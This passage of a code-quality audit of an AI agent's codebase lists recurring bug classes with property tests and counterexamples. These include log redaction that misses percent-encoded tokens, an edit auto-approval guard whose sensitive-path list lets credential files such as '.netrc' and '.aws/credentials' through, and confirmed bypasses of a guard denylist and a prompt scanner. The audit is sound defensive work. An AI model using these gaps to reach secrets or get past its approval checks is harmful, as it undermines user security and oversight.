- Counterexample: **confirmed**. `set_current_board("bee")`, archive bee while `HERMES_KANBAN_BOARD=ex`, unset the env → `connect()` raises `ValueError kanban board 'bee' is archived`, so every default `hermes kanban` call fails.
- Design: a single `_valid_board(slug)` check applied to every candidate.

## KB-6: Same kanban config key parsed differently by boot and live readers
- Invariant: any `kanban.*` value yields a valid cap or the documented safe state, and readers agree. Recurrence: 18 fixes, 2026-05-28..2026-12-01 (69b74c15a3, 2d46af3fa2, e3d377a5a5, e51cdc88b7, af09087220, e1040f3c07, b5e6d83d0a).
- Root cause: per-reader coercion. Boot stores `max_spawn` raw (`gateway/kanban_watchers_dispatcher.py:61`), the live path rejects it (:129), and `_cap_int` accepts `True` and `"3"`.
- Property test: generate YAML values. Assert boot parse == live parse and that `dispatch_once` never raises. Formal: no.
- Counterexample: **confirmed**. `max_spawn: "2"` makes every tick raise `TypeError '>=' not supported between 'int' and 'str'` (`kanban_db_dispatch.py:2061`), and `failure_limit: yes` silently becomes 1.
- Design: parse `kanban:` once into a frozen dataclass at one boundary.

## KB-7 / KB-8 (no counterexample): Schema migration convergence; workspace cleanup containment
- KB-7: opening any legacy or partly migrated board gives the current schema, and reopening is a no-op. 12 fixes (78698381af, 0b547aea03, c70dca3a88, 41f9489cf6, fa72a1edf8). Property: drop random column subsets, `init_db` twice, schema equals fresh. Result: 200 generated schemas, 0 bad. Design: numbered migrations plus `PRAGMA user_version`.
- KB-8: cleanup deletes only strictly under the managed scratch root and never a dir another live task uses. 14 fixes (80ad1609c8, 23115b5c0f, b8a149cf48, 37e89a7abe, 695d53981f, 1920b924bc, b01b1c8b5a). Property: path spellings (`..`, NFC/NFD, symlink-out, sibling prefix) on a temp tree. Result: 13 spellings, all correct. Design: store only a task-derived name and never rmtree a stored absolute path. Lives in `hermes_cli/kanban_db_workspace.py:_cleanup_workspace` (:355).

## MEM-1: A memory-store write changes only the targeted entry
- Invariant: after add, replace, patch or remove, reloading MEMORY.md/USER.md shows exactly the old entries with only the target changed. Recurrence: ~19 fixes, 2026-03-17..2026-10-24 (d81de2f3d8, 6855d17753, 0c4c8f95e1, c2bc93588f, b5ba0abacb, 412512365f, b9013584b2, c3718d5500).
- Root cause: a delimiter-joined list re-parsed on every write, with several matchers (exact, substring, typography-folded) that disagree with each other and with the parse.
- Lives in: `tools/memory_tool_store.py:MemoryStore._mutate` (:355), `add` (:405), `_patch_entry` (:146), `_find_unique_match` (:97), `_parse_entries` (:704).
- Property test: RuleBasedStateMachine with entries over an alphabet containing `\n§\n`, curly quotes and dashes, and a list as the model. Formal: yes (disk text, list, lock holder, per-session read).
- Counterexample: **confirmed** (`_refs/tmp/m1/p1.py`, `p5.py`). `add("beta part one\n§\nbeta part two")` reloads as two entries, and removing one leaves an orphan. On `User said “hello” to Bob`, `patch('said "hello"',…)` reports `no-op` while `remove('said "hello"')` deletes the entry (locate folds typography, splice is byte-exact).
- Design: structured entries (JSON lines) with one round-tripping codec, and one matcher whose span both locate and splice use.

## MEM-2: Memory providers receive exactly the user's typed ask
- Invariant: text handed to `sync_turn`, `prefetch` and `on_turn_start` is the typed ask: no scaffolding, secrets or [SILENT] cron turns, and nothing truncated. Recurrence: ~14 fixes, 2026-04-24..2026-12-07 (c2c55c4443, 87893fe4cb, 88704223d2, 3e5bd8c161, 16f70a2b33, 20efa1ec2c, 085eb933d6, 8a8aaeac86).
- Root cause: the ask is recovered by parsing marker prose back out of the scaffold. Lives in: `session_rules/turns.py:extract_user_instruction_from_skill_message` (:1828), `agent/skill_commands.py:_build_skill_message` (:277).
- Property test: round-trip `extract(build(skill, user_instruction=t)) == t.strip()` for `t` in `st.text()` plus marker strings. Formal: no.
- Counterexample: **confirmed** (`p3.py`). `'summarize:\n\n[Runtime note: from the log] then reply'` comes back as `'summarize:'`.
- Design: carry `typed_ask` as a turn field (exists: 16f70a2b33) and never re-parse it.

## MEM-3: Recalled `<memory-context>` never reaches a user-visible sink
- Invariant: no memory-context span reaches any output (stream, final reply, interim, clarify, replay, cards), for any delta split. Recurrence: ~9 fixes, 2026-04-24..2026-11-25 (5ce5b17a42, c6f6de65b4, 1a602a0139, 2073ba4f80, cb5397e8f9).
- Root cause: the fence is applied per sink. Lives in: `agent/memory_context.py:StreamingContextScrubber` (:31). Property test: split invariance (`concat(feed(chunks)) == feed(whole)`) plus a secret-token no-leak check through each delivery mode. Formal: yes, small (in_span, buf).
- Counterexample: none found (200k random splits, 0). The risk is in sink coverage. Design: one typed `UserVisibleText` choke point.

## HON-1 / HON-2: Honcho config writes lose updates; agent cache key misses routing inputs
- HON-1: no writer of `honcho.json` loses another's field or a rotated refresh token, and an unreadable file is never rewritten as empty. 14 fixes, 2026-07-02..2026-09-12 (0bf9a9ff1b, bb06e1621e, 6966705751, 36c98cb5eb, be8ce602d0, 24b33d42e0). The code left core at 7e53b3ef82 (now a catalog plugin), so there is no baseline counterexample. A weaker sibling, suspected: `hermes_cli/memory_setup.py:274 _save_active_provider` does load→save with no lock. Formal: yes (file, token generation, per-process snapshot, lock). Design: one owner with field-level CAS under a cross-process lock, refusing on a failed strict read.
- HON-2: equal cache signatures imply equal (workspace, peers, session) routing. 5+9 fixes (c03960decd, 55dfb517e4, 0c92bf1614, d96a6d9ab9, d74f13e4a0). Suspected (at `7e53b3ef82^`): `resolve_session_name` reads `session_strategy` and `sessions`, which are absent from `identity_signature`. Consumer: `gateway/run_agent_cache.py:72-96`. Design: hash the routing function's actual inputs.

## ACP-1: Every editor card reaches exactly one final state
- Invariant: every tool, permission or approval card gets exactly one terminal update, on its own call, with the executor's is_error. Recurrence: ~15 fixes, 2026-05-15..2026-12-06 (b38d2d133b, 12d7b4ab9c, 0fc1ebca93, def73eba5c, 58e38f466d, bccd45618c, 48e5655532).
- Root cause: no per-card open→closed record. Completions are matched by tool name in FIFO order (`acp_adapter/events.py:83-86`), and `tool.completed` omits the call id (`agent/tool_executor.py:1197`).
- Property test: RuleBasedStateMachine with a recording fake `conn`. Formal: yes (card id → {pending, open, closed}). Counterexample: suspected. The early return at `tool_executor.py:1191` skips `tool.completed`, which would shift later results onto the wrong card. Design: carry `tool_call_id` in progress events and use an idempotent registry keyed by id.

## ACP-2: A restored session sends a key only to the endpoint that owns it
- Invariant: after resume, switch or restore, the provider identity is unchanged and keys go only to their owning endpoint. Recurrence: ~14 fixes, 2026-03-20..2026-12-08 (0b9526b476, 6351c44dac, 5922bbc78a, 9d3736b7cf, 8a309772a4, e0f67753b4, 0c15379b11).
- Root cause: the row stores a lossy (provider, base_url), and restore re-resolves the key separately. Lives in: `acp_adapter/session.py:_persist` (:433), `_make_agent` (:636).
- Property test: persist→restore over generated configs with shared URLs and origins. Assert the same entry and same-origin key ownership. Formal: yes. Counterexample: suspected. `session.py:654` keeps the recorded URL when the runtime gives no base_url, and `_same_origin` ignores the path (`utils/urls.py:33`). Design: persist an opaque entry id.

## ACP-3 / ACP-4: Edit auto-approval guard drift; reopened-session transcript fidelity
- ACP-3: auto-approve never covers a sensitive or out-of-workspace write target. 7 fixes (5cbf86f1c8, f4ab8e7a1c, 4a71ce3bde, 879e5383a4, a3d70d8318). The guard parses V4A with its own regex (`acp_adapter/edit_approval.py:109`) rather than `tools/patch_parser.py:parse_v4a_patch`. A differential test over 100k bodies found 0 header drift. Suspected: the exact-name sensitive list (:46) lets `.env.staging`, `.netrc` and `.aws/credentials` auto-approve. Design: approve the parser's operation list using one shared sensitive-path predicate.
- ACP-4: reopen, restart, compress or fork shows the same transcript and never deletes history. ~14 fixes (e8e9147377, 5795b3be4e, 897240462a, 723ccda275, 60797460b6, 6ff664ee19). Root cause: two writers (agent append, adapter `_persist` replace). Not exercised. Formal: yes. Design: the agent is the single transcript writer, and replay is a pure function of rows.

## SPK-1: The same voice setting resolves differently per path and profile
- Invariant: sync TTS, streaming TTS, availability probe and STT reach the same (endpoint, key) for one profile's config and env. Recurrence: ~31 fixes, 2026-03-17..2026-12-10 (4fc5733220, ab905401f6, 3356703d1f, d7865939af, 42527e9eac, ed591a5664, cf2dd73ef1, 1c348cb4b7).
- Root cause: inline `cfg or env or default` ladders per provider and path. Lives in: `speech/synthesis/openai_compatible.py:_resolve_openai_audio_client_config` (:40), `speech/synthesis/streaming.py:303`, `speech/transcription/cloud.py:_direct_openai_credentials` (:404).
- Property test: the cross-product of config and env presence, with all resolvers stubbed. Assert they agree. Formal: no.
- Counterexample: suspected. With `OPENAI_BASE_URL` set and `tts.openai.base_url` unset, sync TTS uses `DEFAULT_OPENAI_BASE_URL` (:59) and streaming uses the env URL (streaming.py:303). A whitespace base_url is stripped by STT but not by TTS. Design: one `resolve_audio_endpoint() -> Endpoint` per profile.

## SPK-2: Reasoning text reaches TTS
- Invariant: no reasoning-tag content, URL or code block is spoken on any TTS path. Recurrence: 8 fixes, 2026-05-20..2026-11-09 (d9336e7453, 0dfb5082b7, 25f7bac318, 9b761903b9, 4aac89b429, 03f348e401).
- Root cause: two cleaners. The streaming one uses `THINK_TAG_NAMES` (`streaming.py:68`); the batch one hardcodes `<think` (`speech/synthesis/text_normalize.py:248`).
- Property test: draw a tag from `THINK_TAG_NAMES` (any case, closed or unterminated). Assert it is absent from both pipelines and that they agree. Formal: no.
- Counterexample: **confirmed**. `prepare_spoken_text("<thinking>SECRET PLAN</thinking>Hello there.")` returns `<thinking>SECRET PLAN< >Hello there.`; 9 of the 10 canonical tag names leak. Design: build the regex from `THINK_TAG_NAMES`, or use a single cleaner.

## SPK-3: Shared full-duplex mic ownership
- Invariant: while voice is on, exactly one listener (the latest turn's) holds the mic, and none after shutdown. 8 fixes, 2026-11-15..2026-12-09 (0195179844, 3d33172b64, 82b35103d9, b9dff73f89, 40bf41b595, 619c750293, d5ffc337b0).
- Root cause: four globals mutated from arm, exit, spawn-fail and shutdown (`tui_gateway/methods_voice_listener.py:66-133`). RuleBasedStateMachine with fake threads. Formal: yes (active, owner, gen, closed, threads). Not executed. Design: one lock-owned `MicOwnership` transition object.

## PID-1: Process identity judged by a bare pid, or by comparators that disagree
- Invariant: a recorded process is treated as live or signalled only if it is the same incarnation (pid, start time within tolerance, pidns, boot, not a zombie). Recurrence: ~35 fixes, 2026-06-11..2026-12-10 (e447723149, 7934442e56, 36ede56a66, 12615c8faa, 6c3f8a2542, 7af94f3fda, fd773ff54a, a29cfada03). Shares its root with CRON-8 and KB-4.
- Root cause: identity is re-implemented per subsystem. `gateway/status.py` alone has `_start_times_agree` (:433, 1 ms), `start_time_fingerprints_match` (:446, ±200 ticks) and `_start_times_conflict` (:862, exact, None means agree).
- Property test: model a process table with pid recycling, drift, zombies, namespaces and reboot. Assert every exported predicate gives the same verdict, and "live" only for the same incarnation. Formal: yes.
- Counterexample: **confirmed** that the comparators disagree: `_start_times_conflict(100,101)=True` while `start_time_fingerprints_match(100,101)=True`, and `_start_times_conflict(None,5)=False`. So `_live_pid_from_record` (:867) rejects a 1-tick drift (the macOS case of 36ede56a66) and accepts a recycled pid when no start time was recorded. User-visible impact is suspected.
- Design: a frozen `Incarnation` with one `is_same() -> same|other|unknown`, and signalling APIs that take only an Incarnation.

## PROC-1 / PROC-2: Background-process completion publish-once; PTY EOF model
- PROC-1: exactly one completion notice per notifying process, with the final output, unless it was consumed. 11 fixes (20b759cd02, 41ba90f814, f6945b7662, e36a818033, b730652c3b, 03e6f4f00d, 88a28d17c7). Lives in `terminal_backends/process_registry.py:_move_to_finished` (:1124), `_publish_finished` (:1158). Not executed. Suspected: `_move_to_finished` re-inserts into `_finished` after a prune (:1138). Design: a per-session enum RUNNING→FINISHING→PUBLISHED|CONSUMED with a single CAS.
- PROC-2: closing PTY input sends exactly the number of EOFs the kernel needs, and decoding is chunk-boundary independent. 7+4 fixes (5f7fdab053, cc024e22b0, 60497df456, 69225c7dec, 36572337d4, 7fb5d2bc39, 75bcd86687). **Confirmed** (`_refs/tmp/scripts/pty_eof.py`): Ctrl-R (VREPRINT) with ECHO|IEXTEN gives `model_eofs=2 ... second_cat_ended(extra EOF leaked)=True`, because `tools/process_registry_stdin.py:_control_actions` (:163) has no VREPRINT row. Property: differential against a real PTY (Linux marker). Design: ask the kernel instead of replaying n_tty.

## LOG-1: File log sink lifecycle across rotation, profile deletion and shutdown
- Invariant: each record is written exactly once, to its own profile's log or the default home's if that profile is gone, and never recreates a deleted home. ~21 fixes, 2026-04-26..2026-10-18 (75d2c081c9, eb0cc27201, 2ba97b01d4, d2ebd0606e, 346eaef707, 82f19f928c, 9edfc5db10, c7a942e833).
- Root cause: a stdlib handler patched per external event, with state spread across flags. Lives in: `hermes_logging.py:_ProfileRoutingFileHandler._handler_for_home` (:729), `.emit` (:766). RuleBasedStateMachine over log, rmtree, rotate, rollover, close and release. Formal: yes.
- Counterexample: suspected. A home deleted after the liveness check makes `mkdir_under_hermes_home` raise in `_new_file_handler` (:739); it goes to `handleError` (:793) before the default-home fallback (:770), so the record is dropped. Design: a per-home Sink state machine whose only failure transition is fallback.

## LOG-2: Secrets survive log redaction in encoded contexts
- Invariant: no registered credential shape appears in cleartext in a log line, whatever surrounds it. Recurrence: 240 `fix(redact|redaction)` commits, 2026-03-21..2026-12-07 (40c9a13476, b275a0c9c6, 5a75ee30e4, 2fbd2a2ff6, 8781ff3f35, 9a1af93433). These probably also land in another slice; listed here for the logging sink.
- Root cause: a growing union of regexes with boundary lookarounds over undecoded text. Lives in: `agent/redact.py:_compile_prefix_sub_matcher` (:877-889), `RedactingFormatter.format` (:1976).
- Property test: a secret from each prefix × contexts {percent-encoding, JSON, repr, URL query, NBSP, zero-width}. Assert no 16-char window survives. Formal: no.
- Counterexample: **confirmed**. `fetch https://api.example.com/v1?q=%22ghp_aB3dE5gH7jK9mN1pQ3sT5vX7zA9cE1gH3jK5%22` passes `RedactingFormatter` unchanged (the hex digit of `%22` fails the `(?<![A-Za-z0-9])` lookbehind); the same holds for sk_live, AKIA, xoxb, AIza and hf_. Design: decode (percent, JSON) first, match on decoded spans, then mask back.

## I18N-1: Locale catalogs drift from the English keys
- Invariant: every key used in code exists in every locale with the same placeholders. ~12 fixes, 2026-07-01..2026-11-25 (d00762623b, fb74ddf7fe, a9cc0ac9ff, 2f8d6b5552, 5790154f11, 4079845e4a). Lives in `agent/i18n.py:t` (:244, which returns the unformatted string on a format error at :262).
- Counterexample: none found. 16 locales × 3,553 keys, 0 missing, 0 placeholder mismatches; 2,208 `t()` call sites, 0 unknown keys. Already enforced by `tests/agent/test_i18n.py`. Keep it as a property test; the TypeScript locales were not checked. Formal: no.

## Unscoped `fix:` sample (310 commits, every 11th of 3,413, 2026-02-19..2026-12-04)
Buckets: config/auth/providers 58, tools/skills/terminal 37, desktop/tui 36, gateway delivery 33, agent loop/cache 26,
cron/time/etc 21, pm/update 19, profiles/paths 15, sqlite 6. Uncovered: test/mock/CI drift 19 (no useful property; the fix is
autospec'd mocks), text encoding/escaping/ANSI 9, other 9, Python scoping/imports 6, loose bool coercion 5, Windows 3, merges 8.
So 81% falls in a named slice and 16% is uncovered. Scripts: `_refs/tmp/uns/`.

## UNS-1: User-edited text dialects (BOM, CRLF, locale) and private `.env` parsers
- Invariant: a user file with a BOM, CRLF or a non-UTF-8 locale means exactly what its plain UTF-8/LF version means, to every reader. Recurrence: 3 in sample; 276 `fix` subjects repo-wide match encoding/BOM/locale (9f6b2a64e0, f361232883, 780e098077, 5705b68f70, 021ab58a23, 10cee4905a, 74195d3680), 2026-02-25..2026-10-28.
- Root cause: tolerance is handled per call site (`utf-8-sig` appears in 561 files; there are 7 frontmatter parsers). Lives in: `hermes_cli/main.py:901 _dotenv_has_provider_key`, a private parser that bypasses `hermes_cli/profile_env.py:136 load_env_file`, and frontmatter parsers at `agent/skill_utils.py:75`, `tools/skills_hub_models.py:177`, `cron/skill_blueprints.py:51`.
- Property test: generate env dicts, render them with BOM, CRLF, `export`, inline comments and quotes, and assert both readers agree. Render frontmatter variants and assert all parsers agree. Formal: no.
- Counterexample: suspected. `OPENAI_API_KEY= # fill me in` gives `_dotenv_has_provider_key → True`, while dotenv gives an empty value, so a provider is reported configured and first-run setup may be skipped. Design: one `read_user_text()` and one frontmatter/env parser, lint-enforced.

## UNS-2: Secret redaction over-masks round-trippable text
- Invariant: text with no credential reaches the model and the user unchanged. Recurrence: 18 unscoped and 458 repo-wide redaction subjects (e0ca46cd73 `auth_type="***"` written into source; 475205e30b patch-tool redaction corruption; c2cbe2c97d; 60f436b5f6; 81c716d4e2).
- Root cause: the opacity check is applied only to glued matches (`agent/redact.py:909 _is_glued_identifier`), not to standalone prefix matches (`:143 _GENERIC_SK_PATTERN`). Property test: generated identifiers prefixed `sk-` inside paths satisfy `r(x)==x` unless the token is opaque, and `r(r(x))==r(x)`. Formal: no.
- Counterexample: **confirmed** (default config). `redact_sensitive_text('cd /srv/sk-prod-deployment-01/logs')` gives `'cd /srv/sk-pro...t-01/logs'`, and `'/home/user/projects/sk-learn-demo/app.py'` gives `'/home/user/projects/***/app.py'`. Paired with LOG-2, redaction both under- and over-masks. Design: one opacity gate for all matches, and mask display projections only.

## UNS-3: ANSI/markup sanitisers leave control bytes behind
- Invariant: sanitised output has no ESC/C1 byte and sanitising again changes nothing. Recurrence: 5 in sample; 51 repo-wide (681141a526, 934fbe3c06, 8cb7864110, f3ae1d765d, 55c70f3508, 5e44413b7c), 2026-02-19..2026-08-11.
- Root cause: the regex matches only well-formed sequences. Lives in: `utils/text.py:7-15 _ANSI_ESCAPE_RE`, `strip_ansi` (:46). Property: alphabet {ESC, CSI 0x9b, `[`, `]`, BEL, digits, `m`, `;`, letters}; assert no ESC remains and the function is idempotent. Formal: no.
- Counterexample: **confirmed**. `strip_ansi('\x1b\x1b[31mred')` gives `'\x1bred'` and a second pass gives `'ed'`; `strip_ansi('\x1b\x9b31m')` gives `'\x1b'`. Design: a single-pass tokenizer whose last alternative eats any lone ESC/C1 byte.

## UNS-4: Divergent hand-written bool coercers
- Invariant: one YAML/JSON/env value means the same boolean in every setting. Recurrence: 5 in sample; 114 repo-wide (3c57eaf744, be416cdfa9, 27ec74c68a, 14c91ade32, cb4daf23f3, 7b5c7e939a). Same root cause as KB-6.
- Root cause: about 20 private `_coerce_bool` copies versus `utils/env.py:11 is_truthy_value`. Lives in: `plugins/image_gen/xai/storage.py:25`, `tools/connectors/gateway/config.py:44`, `gateway/bot_loop_guard.py:49`. Property: a differential test of all coercers against the canonical one over `one_of(bool,int,float,text,none)`. Formal: no.
- Counterexample: **confirmed**. xai `_coerce_bool(0, True)` gives True (`storage.enabled: 0` leaves storage on); the connectors coercer gives True for `"disabled"`; `bot_loop_guard._as_bool(2, False)` gives False. Design: config sections parsed into frozen dataclasses with one strict `parse_bool`.

## UNS-5: Python name-binding hazards (NameError / UnboundLocalError)
- Invariant: no reachable path raises NameError or UnboundLocalError. Recurrence: 6 in sample; 25 repo-wide (45fc0bd83a, 85752791ed, ea81aa2eec, 0962cbb2e5, 088d65605a, 9ee94d7d47, 04acfb9673), 2026-03-12..2026-08-25.
- Root cause: function-level imports and deleted constants, with ruff F821 disabled (`ruff.toml`) because of `tui_gateway` `bind_module` rebinding. Property: an import-and-fuzz smoke test (`st.from_type(hints)`) asserting no NameError or UnboundLocalError, plus F821 enabled outside `tui_gateway/` (7 hits). Formal: no.
- Counterexample: **confirmed**. `plugins/model-providers/router/__init__.py:229 _efforts_cache_only` raises `NameError '_DISK_TTL_SECONDS'` (the constant was deleted in 208bd0b65a) with a warm disk mirror, so Router loses its effort list after a warm restart. Design: F821 on, and explicit imports instead of global rebinding.

## Cross-cutting roots (same mistake, several classes)
- Liveness and identity re-derived per subsystem: CRON-8, KB-4, PID-1 (and ACP-1's FIFO matching). One `Incarnation` type plus a fenced lease covers all of them.
- Untyped records decoded at the use site: CRON-4, CRON-9, KB-3, KB-6, UNS-4. Parse at the boundary into frozen types.
- Control signals in free text: CRON-11, MEM-2, CRON-12/13 (text scans in place of effect gates).
- Several matchers or parsers for one thing: CRON-2, MEM-1, SPK-1, SPK-2, ACP-3, UNS-1, LOG-2/UNS-2.

## Summary table
| class | recurrence | test tool | counterexample |
|---|---|---|---|
| CRON-1 DST drift with tz unset | ~20 | Hypothesis | confirmed |
| CRON-2 naive timestamp two rules | 9 | Hypothesis | confirmed |
| CRON-3 schedule grammar / next>base | 15 | Hypothesis | confirmed (`every 0m`, overflow) |
| CRON-4 malformed record freezes scan | ~25 | Hypothesis | confirmed (`skills: 5`) |
| CRON-5 at-most-once per occurrence | ~30 | Hypothesis RuleBasedStateMachine + TLA+ | confirmed (duplicate id) |
| CRON-6 missed-run catch-up policy | ~20 | Hypothesis | none found |
| CRON-7 manual run is extra fire | 12 | RuleBasedStateMachine | none found |
| CRON-8 claim/lease reclaim | ~25 | RuleBasedStateMachine + TLA+ | none found (not run) |
| CRON-9 repeat slot accounting | 12 | RuleBasedStateMachine | none found |
| CRON-10 pause/state machine | 15 | RuleBasedStateMachine + TLA+ | none found |
| CRON-11 [SILENT] text sentinel | ~20 (94 repo) | Hypothesis | confirmed |
| CRON-12 lifecycle guard denylist | 31 | Hypothesis | confirmed (bypasses) |
| CRON-13 prompt scanner | ~20 (55 repo) | Hypothesis | confirmed (both directions) |
| CRON-14 delivery at-most-once + status | ~25 | RuleBasedStateMachine | suspected (thread inheritance) |
| CRON-15 elapsed-time clocks | 12 | Hypothesis | none found |
| TIME-1 locale strftime | 4 | Hypothesis | none found |
| KB-1 dependency gate | 14 | RuleBasedStateMachine | confirmed |
| KB-2 breaker limit | 16 | RuleBasedStateMachine | confirmed |
| KB-3 mixed time encodings | 14 | Hypothesis | confirmed |
| KB-4 run ownership | 18 | RuleBasedStateMachine + TLA+ | none found (not run) |
| KB-5 archived active board | 14 | RuleBasedStateMachine | confirmed |
| KB-6 kanban config parse | 18 | Hypothesis | confirmed |
| KB-7 migration convergence | 12 | Hypothesis | none found |
| KB-8 cleanup containment | 14 | Hypothesis | none found |
| MEM-1 memory store write | ~19 | RuleBasedStateMachine | confirmed |
| MEM-2 typed ask to providers | ~14 | Hypothesis | confirmed |
| MEM-3 memory-context leak | ~9 | Hypothesis | none found |
| HON-1 honcho.json lost update | 14 | RuleBasedStateMachine + TLA+ | none (code left core) |
| HON-2 cache key vs routing | ~14 | Hypothesis | suspected |
| ACP-1 card final state once | ~15 | RuleBasedStateMachine | suspected |
| ACP-2 key/endpoint on restore | ~14 | Hypothesis | suspected |
| ACP-3 edit auto-approve | 7 | Hypothesis (differential) | suspected |
| ACP-4 transcript fidelity | ~14 | RuleBasedStateMachine | none found (not run) |
| SPK-1 voice endpoint resolution | ~31 | Hypothesis | suspected |
| SPK-2 reasoning spoken by TTS | 8 | Hypothesis | confirmed |
| SPK-3 full-duplex mic ownership | 8 | RuleBasedStateMachine | none found (not run) |
| PID-1 process identity | ~35 | RuleBasedStateMachine + TLA+ | confirmed (comparators disagree) |
| PROC-1 completion publish once | 11 | RuleBasedStateMachine | suspected |
| PROC-2 PTY EOF model | 11 | Hypothesis (differential, real PTY) | confirmed |
| LOG-1 log sink lifecycle | ~21 | RuleBasedStateMachine | suspected |
| LOG-2 redaction misses encoded secrets | 240 | Hypothesis | confirmed |
| I18N-1 locale key drift | ~12 | Hypothesis | none found |
| UNS-1 text dialects / .env parsers | 276 repo | Hypothesis | suspected |
| UNS-2 redaction over-masks | 458 repo | Hypothesis | confirmed |
| UNS-3 ANSI sanitiser | 51 repo | Hypothesis | confirmed |
| UNS-4 bool coercers | 114 repo | Hypothesis (differential) | confirmed |
| UNS-5 NameError/UnboundLocal | 25 repo | Hypothesis smoke + F821 | confirmed |
